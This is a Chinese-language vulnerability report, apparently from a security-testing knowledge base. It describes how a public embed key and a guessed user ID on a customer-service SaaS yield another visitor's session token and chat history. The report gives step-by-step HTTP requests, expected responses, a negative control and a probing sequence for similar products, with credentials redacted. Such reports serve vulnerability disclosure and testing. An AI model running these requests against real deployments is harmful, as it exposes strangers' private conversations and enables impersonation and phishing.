# MiChatDesk 客服 SaaS：公开 X-Website-Key + 任意 client.uid → 冒名接管他人访客身份并读取会话历史

## 一句话
`POST /api/embed_session.php` 只校验公开的 `X-Website-Key`。当该实例响应里
`labs.uid_identity_enabled = true` 时，服务端把请求体的 `client.uid` 当作**访客身份主键**：
若该 uid 已存在会话，就直接把那个访客的 `conversation_id` 和 visitor JWT 签发给调用方。
攻击者无需登录，用公开 key + 一个猜到的宿主站 uid 即可冒充他人访客、读其完整聊天记录、
以该身份继续发消息。

- 入口：`POST https://<SAAS>/api/embed_session.php`
- 读取：`GET  https://<SAAS>/api/messages_history.php?conversation_id=<CID>`（Bearer 冒名 token）
- 归类：unauthorized（签发端越权 / 访客身份冒用），high

## 前置条件
1. 目标为 MiChatDesk 同族客服 SaaS，暴露 `POST /api/embed_session.php`；
2. 公开聊天页或嵌入脚本里有 `X-Website-Key`（硬编码在公开 HTML/JS，无需登录）；
3. 目标实例 `labs.uid_identity_enabled = true`（`embed_session` 响应里直接给出，先自查）；
4. 一个已知或可猜测的宿主站用户 uid（常见自增数字 id，"1" 就是高价值首试）。

## 复现步骤（实测）

### 0) 取公开 embed key
在目标公开聊天页 / 嵌入 JS 里检索 `X-Website-Key`（或 `website_key` / `embed_key`）。
key 虽为公开资源，仍按凭据对待，报告正文不写原值。

### 1) 先做身份映射基线：同一个自建 uid 连发两次
```http
POST https://<SAAS>/api/embed_session.php HTTP/1.1
Content-Type: application/json
X-Website-Key: <EMBED_KEY>

{"client":{"uid":"artex_probe_1"}}
```
两次都返回**同一个** `conversation_id` / `visitor_id` → 说明服务端确实按 uid 续接身份。
（若两次不同，说明该实例每次都新建访客，uid_identity 未生效，本条不成立。）

### 2) 把 uid 换成他人既有 id
```http
POST https://<SAAS>/api/embed_session.php HTTP/1.1
Content-Type: application/json
X-Website-Key: <EMBED_KEY>

{"client":{"uid":"1"}}
```
实测回显（字段）：
```json
{"ok":true,"tenant_id":274,"website_id":288,
 "labs":{"uid_identity_enabled":true},
 "conversation_id":<他人 CID>,
 "visitor_id":"v_<他人>",
 "access_token":"<JWT: sub=v_<他人>, tid=274, role=visitor, cid=<他人 CID>>",
 "assigned_agent":{"display_name":"kf001"}}
```
★判据：返回的 `conversation_id` / `visitor_id` 与第 1 步自建身份**不同**，
且 JWT 的 `cid` 就是这个他人 CID —— 即服务端把别人的票据签给了你。

### 3) 用冒名 token 读该访客历史
```http
GET https://<SAAS>/api/messages_history.php?conversation_id=<他人 CID> HTTP/1.1
Authorization: Bearer <第2步 access_token>
```
→ `HTTP 200`，`{"ok":true,"messages":[...5 条...],"has_older":false}`，
包含坐席 `kf001` 的营销消息与图片。到此冒名成立。

### 4) 阴性对照（必做，避免误判）
用**自己** uid 的 visitor token 去读同一个 `conversation_id`：
```http
GET https://<SAAS>/api/messages_history.php?conversation_id=<他人 CID> HTTP/1.1
Authorization: Bearer <自己 uid 的 token，cid=自建 CID>
```
→ `HTTP 403` `{"ok":false,"error":"token scope mismatch"}`。
说明 `messages_history` 本身校验 token 的 cid 作用域，越权来源是
`embed_session` 按 uid 签发了他人的 token，而不是 history 接口裸奔。

### 5) 反证不是固定 demo
`uid="2"`、随机 uid 分别返回各自**新建**的不同 CID；只有 `uid="1"` 命中了既有访客身份。
不同部署/租户的 uid→身份映射各自独立（同产品另一部署用其 own key 打 uid=1 得到的是另一租户下的新身份）。

## 判据汇总（三条同时成立）
1. 同一自建 uid 重复请求返回稳定同一 `conversation_id`/`visitor_id`（uid 是身份键）；
2. 换一个 uid 返回的 `visitor_id` / JWT `sub` **不是**新建值，且能对上该 uid 的既有会话；
3. 用该 token 调 `messages_history` 返回 200 + 非空消息，而用自己的 token 读同一 cid 返回 403。

## 失败时的常见原因
- `labs.uid_identity_enabled=false`：每个 uid 都新建访客，无身份复用。
- uid 不存在：服务端照样 200 并新建身份，看着"成功"但 visitor_id 是新的 —— 必须比对 sub/visitor_id。
- 部署对 uid 做了 HMAC/加盐或要求宿主站签名，裸 uid 无效。
- website key 与域名/租户不匹配 → 401/404。
- 把 `messages_history` 无 token 也 200 的情况当作证据 —— 该接口正常要求 Bearer，且校验 cid 作用域。

## 影响面
- 读他人访客的完整聊天记录、访客资料、图片链接；
- 以他人访客身份继续发消息（社工/钓鱼投递、污染会话）；
- 多租户 SaaS 中 uid 常为宿主站自增 id，枚举成本极低。

## 同类产品探路顺序
1. 公开聊天嵌入页/JS 搜 `X-Website-Key` / `embed_key`；
2. `POST /api/embed_session.php` 自建 uid 连发两次看身份是否稳定；
3. 看响应 `labs` 字段（`uid_identity_enabled` 等）；
4. 试 `uid=1`、小整数、邮箱/手机号；
5. 用返回 token 调 `/api/messages_history.php`，并用自有 token 做 403 对照。

同产品的另一条攻击面（S3 预签名 URL 只签 host → MIME 覆盖 → 租户 CDN 托管任意 HTML，
category=file-upload）见知识库条目 `helpdeskin-saas-s3-presigned-signedheaders-host-content-type`，
两者共用同一个 `/api/embed_session.php` 入口，可一并探测。

## 脱敏说明
embed key、visitor JWT、他人 conversation_id/visitor_id 均以占位符表示；
正文不含任何真实凭据或第三方访客标识原值。tenant_id / website_id 仅作同产品识别特征保留。